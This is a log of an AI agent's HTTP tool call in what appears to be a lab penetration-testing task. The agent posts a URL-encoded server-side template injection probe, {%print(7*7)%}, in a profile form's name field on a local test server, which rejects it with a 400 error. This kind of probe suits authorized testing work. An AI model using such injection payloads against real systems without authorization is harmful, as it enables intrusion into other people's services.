# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_profile_body_print_ssti
- **Call ID**: 3JDPiCzpD2KvhwMMAGGAjQcZJR7

## Parameters

Parameter generation took **2.79s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32848/profile",
    "method": "POST",
    "content-type": "application/x-www-form-urlencoded",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "yes"
  },
  "identifier": "post_profile_body_print_ssti"
}
```

<|TOOL_PARAM_body_WtM3t|>
name=%7B%25print%287%2A7%29%25%7D&lastname=Doe&email=test%40test.com
<|TOOL_PARAM_body_END_WtM3t|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: name=%7B%25print%287%2A7%29%25%7D&lastname=Doe&email=test%40test.com
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32848/profile)
[info] request packet (386 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Content-Length: 68

name=%7B%25print%287%2A7%29%25%7D&lastname=Doe&email=test%40test.com
[info] remote 127.0.0.1:32848 is open
[info] dns: 406ns, connect: 174.511µs, server: 5.379981ms, total: 6.078912ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] request packet [size:386] saved to /home/djx/yakit-projects/temp/http-request-1152749164.txt
[info] response packet [size:422] saved to /home/djx/yakit-projects/temp/http-response-1370283246.txt
[info] response packet (422 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 06:00:18 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

``````````

## STDERR

(empty)
